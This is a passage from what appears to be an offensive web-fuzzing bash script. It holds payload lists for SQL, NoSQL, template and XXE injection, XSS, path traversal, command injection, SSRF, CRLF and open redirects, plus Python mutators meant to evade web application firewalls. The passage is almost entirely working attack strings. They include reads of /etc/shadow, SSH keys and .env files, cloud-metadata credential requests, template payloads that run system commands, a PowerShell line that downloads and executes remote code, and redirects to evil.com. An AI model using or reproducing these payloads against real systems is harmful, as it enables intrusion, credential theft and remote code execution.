%bf%27 OR 1=1-- -
' OR SLEEP(5)=0-- -
' HAVING 1=1-- -
' GROUP BY 1 HAVING 1=1-- -
-1' UNION SELECT NULL-- -
1' ORDER BY 10-- -
' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT(version(),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)-- -
'; SELECT pg_sleep(5)--
' AND 1=(SELECT 1 FROM PG_SLEEP(5))-- -
1' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT version())))-- -
' OR 1=1 LIMIT 1 OFFSET 0-- -
'-' UNION SELECT NULL-- -
" UNION SELECT NULL-- -
' UNION SELECT 1 INTO OUTFILE '/tmp/x'-- -
EOF
      ;;
    nosqli)
      cat <<'EOF'
{"$ne":null}
{"$ne":""}
{"$gt":""}
{"$lt":"zzzz"}
{"$regex":".*"}
{"$regex":"^.*"}
{"$exists":true}
{"$where":"this.username=='admin'"}
{"$where":"return true"}
{"$or":[{"username":"admin"},{"username":{"$ne":""}}]}
{"$and":[{"username":"admin"},{"password":{"$ne":""}}]}
{"username":{"$ne":null},"password":{"$ne":null}}
true
1
[$ne]=1
[$gt]=
[$regex]=.*
username[$ne]=x&password[$ne]=x
' || '1'=='1
'; return true; //
admin' -- 
admin'/*
{"username":"admin","password":{"$gt":""}}
{"login":{"$ne":null}}
";return true;//
'||1==1//
';it=new Mongo;it.find();return jsonON(it.findOne());var _=
EOF
      ;;
    xss)
      cat <<'EOF'
<script>alert(1)</script>
<ScRiPt>alert(1)</ScRiPt>
<script>alert`1`</script>
<svg/onload=alert(1)>
<svg onload=alert(1)>
<svg><script>alert(1)</script></svg>
<img src=x onerror=alert(1)>
<img src=x onerror=alert`1`>
<img src=x onerror=prompt(1)>
<details open ontoggle=alert(1)>
<marquee onstart=alert(1)>
<body onload=alert(1)>
<iframe src=javascript:alert(1)>
<iframe srcdoc=<script>alert(1)</script>>
<input autofocus onfocus=alert(1)>
<video><source onerror=alert(1)></video>
<audio src=x onerror=alert(1)>
<math><mtext><table><mglyph><svg><mtext><textarea><path id="</textarea><img onerror=alert(1) src=1>
<form><button formaction=javascript:alert(1)>x</button></form>
"><svg/onload=alert(1)>
'><svg/onload=alert(1)>
</script><svg/onload=alert(1)>
javascript:alert(1)
javascript:alert`1`
javascript://%0aalert(1)
java%0ascript:alert(1)
JaVaScRiPt:alert(1)
<svg><a><animate attributeName=href values=javascript:alert(1) /><text x=20 y=20>click</text></a></svg>
<svg><animate onbegin=alert(1) attributeName=x dur=1s>
<object data=javascript:alert(1)>
<embed src=javascript:alert(1)>
<isindex type=image src=x onerror=alert(1)>
<keygen autofocus onfocus=alert(1)>
<select autofocus onfocus=alert(1)>
<svg/onload=confirm(1)>
<svg/onload=alert(document.domain)>
<svg/onload=alert(document.cookie)>
<x onpointerover=alert(1)>x</x>
<svg><set attributeName=onmouseover to=alert(1)></svg>
<xss id=x tabindex=1 onactivate=alert(1)></xss>
<svg><a><animate attributeName=href values=javascript:alert(1) begin=0s /><text>click</text></a></svg>
<math href="javascript:alert(1)">click</math>
<a href="data:text/html,<script>alert(1)</script>">x</a>
<svg><script>alert&#40;1&#41;</script></svg>
<img src=x onerror=&#97;&#108;&#101;&#114;&#116;(1)>
{{constructor.constructor('alert(1)')()}}
{{7*7}}
<%=alert(1)%>
EOF
      ;;
    lfi)
      cat <<'EOF'
../../../../etc/passwd
../../../etc/passwd
../../etc/passwd
..%2f..%2f..%2fetc%2fpasswd
..%252f..%252f..%252fetc%252fpasswd
....//....//....//etc/passwd
..%c0%af..%c0%af..%c0%afetc%c0%afpasswd
..%ef%bc%8f..%ef%bc%8fetc%ef%bc%8fpasswd
%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd
%252e%252e%252f%252e%252e%252fetc%252fpasswd
..;/..;/..;/etc/passwd
....;/....;/etc/passwd
..%00/etc/passwd
/etc/passwd
/proc/self/environ
/proc/self/cmdline
/proc/self/fd/0
/proc/version
/var/log/apache2/access.log
/var/log/nginx/access.log
/var/log/auth.log
/etc/hostname
/etc/hosts
/etc/shadow
/etc/group
/etc/mysql/my.cnf
/root/.ssh/id_rsa
/root/.bash_history
/home/*/.ssh/id_rsa
C:\Windows\win.ini
C:\Windows\System32\drivers\etc\hosts
C:\boot.ini
WEB-INF/web.xml
web.config
../WEB-INF/web.xml
../../WEB-INF/web.xml
../application.properties
../../application.properties
../../application.yml
../../config/database.yml
../../.env
../.env
../../../.env
../../config.php~
../../wp-config.php~
../../index.php~
../../index.php.bak
php://filter/convert.base64-encode/resource=/etc/passwd
php://filter/read=convert.base64-encode/resource=index.php
php://filter/resource=/etc/passwd
php://input
php://expect
expect://id
file:///etc/passwd
file:///c:/windows/win.ini
data://text/plain,<?php system('id'); ?>
zip://../../etc/passwd%23file
phar://../../test.jpg/test.txt
compress.zlib://../../etc/passwd
/\..\..\..\windows\win.ini
EOF
      ;;
    rce)
      cat <<'EOF'
;id
;id;
;whoami
;uname -a
;cat /etc/passwd
|id
|whoami
|uname -a
||id
||whoami
&&id
&&whoami
`id`
`whoami`
$(id)
$(whoami)
${IFS}id
;${IFS}id
|${IFS}id
%0aid
%0awhoami

id
;sleep 5
|sleep 5
;ping -c 1 127.0.0.1
|ping -c 1 127.0.0.1
;curl http://127.0.0.1
;wget http://127.0.0.1
;nslookup `id`.example.com
|nslookup `id`.example.com
;env
|env
;printenv
;phpinfo()
;echo vulnerable
;php -r "system('id');"
";id;"
'|id|'
;shell_exec('id')
;s:2:"id";
;s:3:"id";
|id|base64
;echo YWJjZA==|base64 -d
;echo${IFS}YQ==|base64${IFS}-d
;$(echo${IFS}Y2F0IC9ldGMvcGFzc3dk|base64${IFS}-d)
& whoami
& cat /etc/passwd
& ping -n 5 127.0.0.1
cmd /c whoami
cmd /c dir
powershell -c whoami
powershell IEX (New-Object Net.WebClient).DownloadString('http://127.0.0.1')
EOF
      ;;
    ssti)
      cat <<'EOF'
{{7*7}}
${7*7}
<%= 7*7 %>
#{7*7}
{{7*'7'}}
${{7*7}}
{{config}}
{{self}}
{{request}}
{{request.application}}
{{settings}}
{{''.__class__.__mro__[1].__subclasses__()}}
{{''.__class__.__mro__[2].__subclasses__()}}
{{cycler.__init__.__globals__.os.popen('id').read()}}
{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}
{{[].__class__.__base__.__subclasses__()[127].__init__.__globals__['os'].popen('id').read()}}
{{lipsum.__globals__['os'].popen('id').read()}}
{{url_for.__globals__['os'].popen('id').read()}}
{{get_flashed_messages.__globals__.__builtins__.__import__('os').popen('id').read()}}
{{''.__class__.__mro__[1].__subclasses__()[407]('id',shell=True,stdout=-1).communicate()}}
{{''['__class__']['__mro__'][2]['__subclasses__']()}}
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}
{{['id']|filter('system')}}
{{['id']|map('system')|join}}
{system('id')}
{php}echo `id`;{/php}
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}
${"freemarker.template.utility.Execute"?new()("id")}
<#assign classloader=object?api.class.protector>
{{=it.uri}}
${pageContext}
<%= system('id') %>
<%= Runtime.getRuntime().exec('id') %>
#{T(java.lang.Runtime).getRuntime().exec('id')}
#{T(java.lang.Runtime).getRuntime().exec(new String[]{'id'})}
${T(java.lang.Runtime).getRuntime().exec('id')}
{{'a'.getClass().forName('java.lang.Runtime').getRuntime().exec('id')}}
{{[].getClass().forName('java.lang.Runtime').getRuntime().exec('id')}}
{{7*7}}
${7*7}
EOF
      ;;
    ssrf)
      cat <<'EOF'
http://127.0.0.1
http://127.0.0.1:80
http://127.0.0.1:22
http://127.0.0.1:6379
http://localhost
http://localhost:8080
http://0.0.0.0
http://[::1]
http://2130706433
http://0x7f000001
http://0177.0.0.1
http://127.1
http://127.0.1
http://0x7f.0x0.0x0.0x1
http://169.254.169.254/latest/meta-data/
http://169.254.169.254/latest/meta-data/iam/security-credentials/
http://100.100.100.200/latest/meta-data/
http://metadata.google.internal/computeMetadata/v1/
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token
file:///etc/passwd
file:///c:/windows/win.ini
gopher://127.0.0.1:6379/_INFO
http://127.0.0.1:6379/INFO
dict://127.0.0.1:6379/INFO
ftp://127.0.0.1/
tftp://127.0.0.1/
gopher://127.0.0.1:25/_HELO%20x%0d%0a
http://localhost:8080/admin
http://127.0.0.1@evil.com/
http://evil.com@127.0.0.1/
http://127.0.0.1%23@evil.com/
http://127.0.0.1%2523@evil.com/
//127.0.0.1
///127.0.0.1
..;/127.0.0.1
http://%31%32%37.0.0.1/
http://%32%31%33%30%37%36%34%34%33%33/
EOF
      ;;
    xxe)
      cat <<'EOF'
<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r>
<?xml version="1.0"?><!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><r>&xxe;</r>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>
<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>
<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "file:///etc/passwd"> %xxe;]>
<!DOCTYPE foo [<!ENTITY % a "<!ENTITY xxe SYSTEM 'file:///etc/passwd'>"> %a;]>
<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://127.0.0.1/">]><foo>&xxe;</foo>
<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">]><foo>&xxe;</foo>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "expect://id">]><foo>&xxe;</foo>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "jar:file:///etc/passwd!//x">]><foo>&xxe;</foo>
<!DOCTYPE foo SYSTEM "file:///etc/passwd">
<?xml version="1.0"?><foo>&xxe;</foo>
EOF
      ;;
    crlf)
      cat <<'EOF'
%0d%0aSet-Cookie: x=y
%0d%0aLocation: https://evil.com
%0d%0aSet-Cookie:%20x=y
%0D%0ASet-Cookie:%20x=y
%250d%250aSet-Cookie:%20x=y
%e5%98%8a%e5%98%8dSet-Cookie: x=y
%0aSet-Cookie: x=y
%0dSet-Cookie: x=y
%0a%0dSet-Cookie: x=y
%0d%0aContent-Length: 0%0d%0a%0d%0a
%0d%0aTransfer-Encoding: chunked%0d%0a%0d%0a0%0d%0a%0d%0a
%0d%0aX-Injected: yes
%0aX-Injected: yes
\r\nSet-Cookie: x=y
%00%0d%0aSet-Cookie: x=y
%20%0d%0aSet-Cookie: x=y
EOF
      ;;
    openredirect)
      cat <<'EOF'
//evil.com
///evil.com
//evil.com/%2f%2f..
https://evil.com
http://evil.com
//%65vil.com
/%2f%2fevil.com
/\evil.com
\\evil.com
////evil.com
/%5c%5cevil.com
https:evil.com
http:/evil.com
https://evil.com/%5c@127.0.0.1
javascript:alert(1)
javascript://evil.com/%0aalert(1)
data:text/html,<script>alert(1)</script>
EOF
      ;;
    *)
      # generic probes
      cat <<'EOF'
{{7*7}}
${7*7}
EOF
      ;;
  esac
}

# -------------------------
# Extra mutators for new types
# -------------------------
mutate_nosqli() {
  local p="$1"
  python3 - "$p" <<'PY'
import sys, urllib.parse, re
p = sys.argv[1]
out=[]; seen=set()
def add(x):
    if x and x not in seen: seen.add(x); out.append(x)
add(p)
add(p.replace('$','%24'))
add(p.replace('"','%22').replace("'",'%27'))
add(urllib.parse.quote(p, safe=''))
add(urllib.parse.quote(urllib.parse.quote(p, safe=''), safe=''))
add(p.replace('true','True').replace('false','False'))
add(re.sub(r'[$]ne','$ne"',p))
add(p.replace('{','{ ').replace('}', ' }'))
add(p.replace('=', '%3d'))
add(p.replace('&','%26'))
add(p.replace('$where','%24where'))
add(p.replace('{','%7b').replace('}','%7d'))
for x in out: print(x)
PY
}

mutate_ssrf() {
  local p="$1"
  python3 - "$p" <<'PY'
import sys, urllib.parse, re
p = sys.argv[1]
out=[]; seen=set()
def add(x):
    if x and x not in seen: seen.add(x); out.append(x)
add(p)
add(urllib.parse.quote(p, safe=''))
add(urllib.parse.quote(urllib.parse.quote(p, safe=''), safe=''))
add(p.replace('http','%68%74%74%70',1))
add(p.replace('127.0.0.1','2130706433'))
add(p.replace('127.0.0.1','0x7f000001'))
add(p.replace('127.0.0.1','0177.0.0.1'))
add(p.replace('127.0.0.1','127.1'))
add(p.replace('127.0.0.1','127.0.1'))
add(p.replace('localhost','127.0.0.1'))
add(p.replace('localhost','2130706433'))
add(p.replace('169.254.169.254','2852039166'))
add('//'+p if not p.startswith('//') else p)
add('///'+p)
for x in out: print(x)
PY
}

mutate_xxe() {
  local p="$1"
  python3 - "$p" <<'PY'
import sys, urllib.parse, re
p = sys.argv[1]
out=[]; seen=set()
def add(x):
    if x and x not in seen: seen.add(x); out.append(x)
add(p)
add(p.replace('<','%3C').replace('>','%3E'))
add(p.replace('"','%22').replace("'","%27"))
add(urllib.parse.quote(p, safe=''))
add(p.replace(' ','%20'))
add(p.replace('<?xml','<?xml%20'))
add(p.replace('SYSTEM','SYSTEM '))
add(p.replace('SYSTEM ','SYSTEM\t'))
add(p.replace('file://','%66ile://'))
for x in out: print(x)
PY
}

mutate_crlf() {
  local p="$1"
  python3 - "$p" <<'PY'
import sys, urllib.parse
p = sys.argv[1]
out=[]; seen=set()
def add(x):
    if x and x not in seen: seen.add(x); out.append(x)
add(p)
add(p.upper().replace('%0A','%0A'))
add(p.replace('%0d','%0D').replace('%0a','%0A'))
add(p.replace('%0d%0a','%250d%250a'))
add(urllib.parse.quote(p, safe=''))
add(p.replace('%0d%0a','%E5%98%8A%E5%98%8D'))
add(p.replace('%0d%0a','\r\n'))
add(p.replace('%0d%0a','%0a'))
add(p.replace('%0d%0a','%0d'))
for x in out: print(x)
PY
}

# -------------------------
# Payload mutation generators
# -------------------------
# Each generator prints one payload per line.

mutate_sqli() {
  local p="$1"
  python3 - "$p" <<'PY'
import sys, urllib.parse, re
p = sys.argv[1]
out = []
seen = set()
def add(x):
    if x is None: return
    if x not in seen:
        seen.add(x); out.append(x)

add(p)

# --- derive prefix/suffix context from original payload ---
# Try to detect quote char and any prefix before it (e.g. admin')
m = re.match(r"^([^'\"]*?)(['\"])(.*)$", p, re.DOTALL)
prefix = ""
quote = "'"
suffix = ""
if m:
    prefix = m.group(1) + m.group(2)  # e.g. admin'
    quote = m.group(2)
    rest = m.group(3)
else:
    # numeric or no-quote payload
    prefix = p
    quote = ""

# Common comment endings
comments = ["-- -", "#", "--+-", "/*", "-- - "]

# --- Function/tautology-based bypass payloads (high value for WAF bypass) ---
# These avoid the classic OR 1=1 pattern many WAFs block
func_tautologies = [
    " OR JSON_VALID(id)-- -",
    " OR JSON_KEYS(id)-- -",
    " OR JSON_LENGTH('{}')-- -",
    " OR JSON_CONTAINS('1','1')-- -",
    " OR JSON_CONTAINS('true','true')-- -",
    " OR LAST_INSERT_ID()-- -",
    " OR GTID_SUBSET(CONCAT(0x7e,(VERSION()),0x7e),1)-- -",
    " OR EXTRACTVALUE(1,CONCAT(0x7e,VERSION()))-- -",
    " OR UPDATEXML(1,CONCAT(0x7e,VERSION()),1)-- -",
    " OR 1-- -",
    " OR true-- -",
    " OR NOT 0-- -",
    " OR 2>1-- -",
    " OR 1<2-- -",
    " OR 1 LIKE 1-- -",
    " OR 1 BETWEEN 0 AND 2-- -",
    " OR 'x'='x'-- -",
    " OR 2=2-- -",
    " OR 1337=1337-- -",
    " OR 'a'LIKE'a'-- -",
    " OR 1 IN (1)-- -",
    " OR 1=1-- -",
    " OR 1=1#",
    " OR 1=1/*",
    " || 1=1-- -",
    " || true-- -",
    " OR JSON_VALID(id)#",
    " OR JSON_VALID(id)/*",
    ") OR JSON_VALID(id)-- -",
    "') OR JSON_VALID(id)-- -",
    " OR 1=1 LIMIT 1-- -",
    " OR 1=1 LIMIT 1#",
    # More function-based / WAF-evasion tautologies
    " OR GREATEST(1,2)=2-- -",
    " OR LEAST(1,2)=1-- -",
    " OR COALESCE(1,2)=1-- -",
    " OR IF(1=1,1,0)-- -",
    " OR IF(1,1,0)-- -",
    " OR ELT(1,1)=1-- -",
    " OR FIELD(1,1)=1-- -",
    " OR STRCMP('a','a')=0-- -",
    " OR FIND_IN_SET(1,'1,2')-- -",
    " OR INSTR('abc','a')-- -",
    " OR LOCATE('a','abc')-- -",
    " OR POSITION('a' IN 'abc')-- -",
    " OR SUBSTR('a',1,1)='a'-- -",
    " OR MID('a',1,1)='a'-- -",
    " OR LEFT('a',1)='a'-- -",
    " OR RIGHT('a',1)='a'-- -",
    " OR ASCII('A')=65-- -",
    " OR ORD('A')=65-- -",
    " OR HEX('A')=41-- -",
    " OR CHAR(65)='A'-- -",
    " OR CONV(1,10,10)=1-- -",
    " OR BIN(1)=1-- -",
    " OR OCT(1)=1-- -",
    " OR CRC32('a')=CRC32('a')-- -",
    " OR MD5('a')=MD5('a')-- -",
    " OR SHA1('a')=SHA1('a')-- -",
    " OR SOUNDEX('a')=SOUNDEX('a')-- -",
    " OR SPACE(0)=''-- -",
    " OR REVERSE('a')='a'-- -",
    " OR LCASE('A')='a'-- -",
    " OR UCASE('a')='A'-- -",
    " OR TRIM(' a ')='a'-- -",
    " OR LENGTH('a')=1-- -",
    " OR CHAR_LENGTH('a')=1-- -",
    " OR BIT_COUNT(1)-- -",
    " OR CONNECTION_ID()-- -",
    " OR DATABASE() LIKE '%'-- -",
    " OR USER() LIKE '%'-- -",
    " OR VERSION() LIKE '%'-- -",
    " OR @@version LIKE '%'-- -",
    " OR 1 REGEXP 1-- -",
    " OR 1 RLIKE 1-- -",
    " OR 1 DIV 1-- -",
    " OR 1 MOD 1=0-- -",
    " OR POW(1,1)=1-- -",
    " OR FLOOR(1)=1-- -",
    " OR CEIL(1)=1-- -",
    " OR ROUND(1)=1-- -",
    " OR ABS(1)=1-- -",
    " OR SIGN(1)=1-- -",
    " OR PI()>3-- -",
    " OR RAND()>=0-- -",
    " OR UUID() LIKE '%'-- -",
    " OR ISNULL(NULL)-- -",
    " OR IFNULL(1,0)-- -",
    " OR NULLIF(1,2)-- -",
    " OR (SELECT 1)=1-- -",
    " OR EXISTS(SELECT 1)-- -",
    " OR 1=1 ORDER BY 1-- -",
    " OR 1 GROUP BY 1-- -",
    " OR 1 HAVING 1-- -",
    " OR JSON_TYPE('{}')='OBJECT'-- -",
    " OR JSON_VALID(0x7b7d)-- -",
]

# Build payloads using detected prefix
if quote:
    base = prefix  # e.g. admin'
    for t in func_tautologies:
        add(base + t)
    # no-space variants of key ones
    key = [
        "OR JSON_VALID(id)-- -",
        "OR JSON_KEYS(id)-- -",
        "OR 2>1-- -",
        "OR true-- -",
        "OR 1-- -",
        "OR NOT 0-- -",
        "OR 'x'='x'-- -",
    ]
    for t in key:
        add(base + "/**/" + t.replace(" ", "/**/"))
        add(base + "%0a" + t.replace(" ", "%0a"))
        add(base + "%09" + t.replace(" ", "%09"))
        add(base + "%0d%0a" + t.replace(" ", "%0d%0a"))
        add(base + "%0c" + t.replace(" ", "%0c"))
        add(base + "%a0" + t.replace(" ", "%a0"))
        add(base + "/*!" + t.replace(" ", "*/%20/*!") + "*/")
    # case variants
    for t in [" OR JSON_VALID(id)-- -", " OR JSON_KEYS(id)-- -", " OR 1=1-- -", " OR 2>1-- -", " OR true-- -"]:
        add(base + t.replace("OR","oR").replace("JSON_VALID","jSoN_vAlId").replace("JSON_KEYS","jSoN_kEyS").replace("TRUE","tRuE"))
        add(base + t.replace("OR","Or").replace("JSON_VALID","Json_Valid").replace("JSON_KEYS","Json_Keys"))
    # quoted-stringless / compact
    add(base + "||JSON_VALID(id)-- -")
    add(base + "||1-- -")
    add(base + " OR/**/JSON_VALID(id)-- -")
    add(base + " OR%0aJSON_VALID(id)--%0a-")
    add(base + " OR%09JSON_VALID(id)--%09-")
    add(base + " OR%0cJSON_VALID(id)--%0c-")
    add(base + " OR%a0JSON_VALID(id)--%a0-")
    add(base + " OR%0d%0aJSON_VALID(id)--%0d%0a-")
    # double-encoded space/comment variants
    add(base + "%20OR%20JSON_VALID(id)--%20-")
    add(base + "%2520OR%2520JSON_VALID(id)--%2520-")
    # MySQL version-comment wrapped
    add(base + "/*!50000OR*/%20JSON_VALID(id)--%20-")
    add(base + "/*!OR*/%20JSON_VALID(id)--%20-")
    # no-space parentheses style
    add(base + "||JSON_VALID(id)#")
    add(base + "||JSON_VALID(id)/*")
    add(base + " OR(1)-- -")
    add(base + " OR(1)#")
    # common auth bypass extras
    add(base + "'='")
    add(base + " OR 'x'='x'-- -")
    add(base + " OR 1=1-- -")
    add(base + " OR 1=1#")
else:
    # numeric context
    for t in func_tautologies:
        add(p + t)
        add("1" + t)

# --- Obfuscation mutations of the original payload ---

# Case randomization for keywords
def mix_case(s):
    repl = {
        'select':'SeLeCt','union':'UnIoN','from':'FrOm','where':'WhErE','and':'aNd','or':'oR','null':'NuLl','sleep':'sLeEp'
    }
    for k,v in repl.items():
        s = re.sub(r'\b'+k+r'\b', v, s, flags=re.I)
    return s
add(mix_case(p))

# Space replacements
for sp in ['/**/', '%20', '+', '%09', '%0a', '%0b', '%a0', '%0d']:
    add(p.replace(' ', sp))

# Inline comments between keywords
def comment_kw(s):
    for k in ['union','select','from','where','and','or']:
        s = re.sub(r'\b'+k+r'\b', lambda m: m.group(0)[:2].upper() + '/**/' + m.group(0)[2:].upper(), s, flags=re.I)
    return s
add(comment_kw(p))

# MySQL version comments
def mysql_ver(s):
    for k in ['UNION','SELECT','FROM','WHERE','AND','OR']:
        s = re.sub(r'\b'+k+r'\b', '/*!50000'+k+'*/', s, flags=re.I)
    return s
add(mysql_ver(p))

# Double URL encode key chars
add(p.replace("'",'%2527').replace(' ','%2520').replace('"','%2522').replace('=','%253D').replace('--','%252D%252D'))
# URL encode
add(urllib.parse.quote(p, safe=''))
# encode spaces/quotes
add(p.replace("'",'%27').replace(' ','%20').replace('"','%22'))

# Quote swap
if "'" in p:
    add(p.replace("'",'"'))

# Comment terminator variations
if '--' in p:
    add(p.replace('--','-- -'))
    add(p.replace('--','#'))
    add(p.replace('--',';%00'))
    add(p.replace('--','/*'))

# Operator alternatives
add(re.sub(r'\bor\b','||', p, flags=re.I))
add(re.sub(r'\band\b','&&', p, flags=re.I))

# OR/AND 1=1 variations
if re.search(r'\bor\s+1=1\b', p, flags=re.I):
    add(re.sub(r'\bor\s+1=1\b', 'OR 2=2', p, flags=re.I))
    add(re.sub(r'\bor\s+1=1\b', "OR 'a'='a'", p, flags=re.I))
    add(re.sub(r'\bor\s+1=1\b', 'OR 1 LIKE 1', p, flags=re.I))
    add(re.sub(r'\bor\s+1=1\b', '||1=1', p, flags=re.I))
    add(re.sub(r'\bor\s+1=1\b', 'OR JSON_VALID(id)', p, flags=re.I))
    add(re.sub(r'\bor\s+1=1\b', 'OR JSON_KEYS(id)', p, flags=re.I))
    add(re.sub(r'\bor\s+1=1\b', 'OR true', p, flags=re.I))
    add(re.sub(r'\bor\s+1=1\b', 'OR 2>1', p, flags=re.I))
if re.search(r'\band\s+1=1\b', p, flags=re.I):
    add(re.sub(r'\band\s+1=1\b', 'AND 2=2', p, flags=re.I))
    add(re.sub(r'\band\s+1=1\b', "AND 'a'='a'", p, flags=re.I))
    add(re.sub(r'\band\s+1=1\b', '&&1=1', p, flags=re.I))

# Double-write bypass
add(re.sub(r'\bunion\b','UNunionION', p, flags=re.I))
add(re.sub(r'\bselect\b','SELselectECT', p, flags=re.I))
add(re.sub(r'\bunion\b','UNunionION', re.sub(r'\bselect\b','SELselectECT', p, flags=re.I), flags=re.I))

# Scientific notation
add(re.sub(r'\b1=1\b','1e0=1e0', p))

# equals -> LIKE
add(re.sub(r'=\s*([0-9\'"])', r' LIKE \1', p))

# Null byte prefix
add('%00' + p)

# Backslash escape trick
add(p.replace("'", "\\'"))

# Mixed case + comments + compact
add(re.sub(r'\s+', '/**/', mix_case(comment_kw(p))))

# Parentheses/space encoded
add(p.replace('(','%28').replace(')','%29').replace(' ','%20'))

# Extra common WAF bypass forms
add(re.sub(r'\bor\b', '||', re.sub(r'\s+', '/**/', p, flags=re.I), flags=re.I))
add(re.sub(r'\band\b', '&&', re.sub(r'\s+', '/**/', p, flags=re.I), flags=re.I))

# Trim common suffixes
add(p.rstrip() + '/*')

# Time-based alternative (if sleep present)
if re.search(r'sleep\s*\(', p, flags=re.I):
    add(re.sub(r'sleep\s*\((\d+)\)', r'SLEEP(\1)', p, flags=re.I))
    add(re.sub(r'sleep\s*\((\d+)\)', r'BENCHMARK(5000000,MD5(1))', p, flags=re.I))

# Newline-comment variant that often bypasses ModSecurity-like rules
if quote:
    add(base + "%0aOR%0a1=1%0a--%0a-")
    add(base + "%0aOR%0aJSON_VALID(id)%0a--%0a-")
    add(base + "%0aOR%0atrue%0a--%0a-")

# Unicode encoding bypass (for some strict WAFs)
def unicode_encode(s):
    out = []
    for ch in s:
        if ch in 'aeiouAEIOU':
            out.append(f'\\u00{ord(ch):02x}')
        else:
            out.append(ch)
    return ''.join(out)
add(unicode_encode(p))

# Hex encoding of operators
add(re.sub(r'=', '%3D', p))
add(re.sub(r'\bor\b', '%6F%72', p, flags=re.I))
add(re.sub(r'\band\b', '%61%6E%64', p, flags=re.I))

# Triple URL encoding (extreme bypass)
add(p.replace("'",'%252527').replace(' ','%252520').replace('"','%252522').replace('=','%25253D'))

# Use of inner parentheses for keyword breaking
add(re.sub(r'\b(select|union|and|or)\b', r'((\1))', p, flags=re.I))

# Use of bitwise operators in numeric context
add(re.sub(r'\bor\s+\d+\s*=\s*\d+', lambda m: m.group(0).replace('or', '|'), p, flags=re.I))
add(re.sub(r'\band\s+\d+\s*=\s*\d+', lambda m: m.group(0).replace('and', '&'), p, flags=re.I))

# Use of CASE WHEN for boolean logic
add(re.sub(r'\bor\s+1=1\b', 'OR CASE WHEN 1=1 THEN 1 ELSE 0 END', p, flags=re.I))
add(re.sub(r'\band\s+1=1\b', 'AND CASE WHEN 1=1 THEN 1 ELSE 0 END', p, flags=re.I))

# Use of BETWEEN operator
add(re.sub(r'\bor\s+1=1\b', 'OR 1 BETWEEN 1 AND 1', p, flags=re.I))
add(re.sub(r'\band\s+1=1\b', 'AND 1 BETWEEN 1 AND 1', p, flags=re.I))

# Use of IN operator
add(re.sub(r'\bor\s+1=1\b', 'OR 1 IN (1)', p, flags=re.I))
add(re.sub(r'\band\s+1=1\b', 'AND 1 IN (1)', p, flags=re.I))

# Use of XOR operator
add(re.sub(r'\bor\s+1=1\b', 'OR 1 XOR 0', p, flags=re.I))
add(re.sub(r'\band\s+1=1\b', 'AND 1 XOR 0', p, flags=re.I))

# Use of scientific notation in numbers
add(re.sub(r'\b\d+\b', lambda m: str(int(m.group(0))) + 'e0', p))

# Use of decimal notation for booleans
add(re.sub(r'\b1\b', '1.0', p))
add(re.sub(r'\b0\b', '0.0', p))

# Use of NOT operator
add(re.sub(r'\bor\b', 'NOT NOT OR', p, flags=re.I))
add(re.sub(r'\band\b', 'NOT NOT AND', p, flags=re.I))

# MySQL specific bypasses
add(re.sub(r'\b(select|union|and|or)\b', r'/*!00000\1*/', p, flags=re.I))
add(re.sub(r'\b(select|union|and|or)\b', r'/*!50000\1*/', p, flags=re.I))
add(re.sub(r'\b(select|union|and|or)\b', r'/*!44545\1*/', p, flags=re.I))

# PostgreSQL specific bypasses
add(re.sub(r'\bor\b', '||', p, flags=re.I))
add(re.sub(r'\band\b', '&&', p, flags=re.I))
add(re.sub(r'--', '#', p))

# MSSQL specific bypasses
add(re.sub(r'--', '--', p))
add(re.sub(r'\bor\b', ' OR ', p, flags=re.I))
add(re.sub(r'\band\b', ' AND ', p, flags=re.I))

# Oracle specific bypasses
add(re.sub(r'--', '', p))
add(re.sub(r'\bor\b', ' OR ', p, flags=re.I))
add(re.sub(r'\band\b', ' AND ', p, flags=re.I))

# SQLite specific bypasses
add(re.sub(r'--', '--', p))
add(re.sub(r'\bor\b', ' OR ', p, flags=re.I))
add(re.sub(r'\band\b', ' AND ', p, flags=re.I))

for x in out:
    print(x)
PY
}

mutate_xss() {
  local p="$1"
  python3 - "$p" <<'PY'
import sys, urllib.parse
p = sys.argv[1]
out = []
def add(x):
    if x and x not in seen:
        seen.add(x); out.append(x)
seen=set()

add(p)
# Case mixing
add(p.replace('script','ScRiPt').replace('SCRIPT','ScRiPt').replace('alert','aLeRt').replace('ALERT','aLeRt')
    .replace('onerror','oNeRrOr').replace('onload','oNlOaD').replace('svg','sVg').replace('img','iMg').replace('prompt','pRoMpT'))
# URL encode angle brackets
add(p.replace('<','%3C').replace('>','%3E'))
# Double encode
add(p.replace('<','%253C').replace('>','%253E').replace('"','%2522').replace("'",'%2527'))
# Null byte injection
add(p.replace('<script','<scr%00ipt').replace('<SCRIPT','<scr%00ipt'))
add(p.replace('<script','<scri%00pt').replace('<SCRIPT','<scri%00pt'))
# Tag breaking
add(p.replace('<script>','<scr<script>ipt>').replace('</script>','</scr</script>ipt>'))
# Common alternative vectors
if 'alert' in p.lower():
    for v in [
        '<svg/onload=alert(1)>',
        '<svg onload=alert`1`>',
        '<img src=x onerror=alert(1)>',
        '<img/src=x/onerror=alert(1)>',
        '<details open ontoggle=alert(1)>',
        '<body onload=alert(1)>',
        '<marquee onstart=alert(1)>',
    ]: add(v)
# Spacing/delimiter bypass
add(p.replace(' ','%09'))
add(p.replace(' ','%0a'))
add(p.replace(' ','%2f'))
add(p.replace(' ','+'))
# Quote bypass
add(p.replace("'",'&#39;').replace('"','&#34;'))
add(p.replace("'",'%27').replace('"','%22'))
# No parentheses
